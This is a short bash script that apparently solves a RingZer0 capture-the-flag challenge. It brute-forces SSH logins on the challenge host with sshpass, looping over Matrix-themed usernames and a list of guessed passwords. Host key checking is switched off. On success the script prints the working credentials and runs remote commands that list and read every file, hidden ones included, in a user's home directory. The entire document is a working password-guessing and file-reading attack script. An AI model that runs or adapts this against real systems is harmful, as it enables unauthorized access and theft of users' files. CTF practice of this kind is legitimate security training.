#!/usr/bin/env bash
set -u

HOST="challenges.ringzer0ctf.com"
PORT="10089"

users=(neo trinity architect oracle cypher)
passwords=(
  "999000000"
  "999,000,000"
  "VNZDDLq2x9qXCzVdABbR1HOtz"
  "morpheus"
  "trinity"
  "neo"
  "matrix"
  "Matrix"
)

for u in "${users[@]}"; do
  for p in "${passwords[@]}"; do
    out="$(sshpass -p "$p" ssh \
      -o StrictHostKeyChecking=no \
      -o UserKnownHostsFile=/tmp/rz_known_hosts \
      -o ConnectTimeout=5 \
      -o PreferredAuthentications=password \
      -o PubkeyAuthentication=no \
      -p "$PORT" "$u@$HOST" 'echo LOGIN_OK:$USER:$HOME; ls -la /home/trinity 2>&1; cat /home/trinity/* /home/trinity/.* 2>&1' 2>&1)"
    code=$?
    if [ "$code" -eq 0 ] || printf '%s\n' "$out" | grep -q 'LOGIN_OK'; then
      echo "=== SUCCESS user=$u pass=$p ==="
      printf '%s\n' "$out"
      exit 0
    fi
    echo "tried user=$u pass=$p code=$code"
  done
done

exit 1
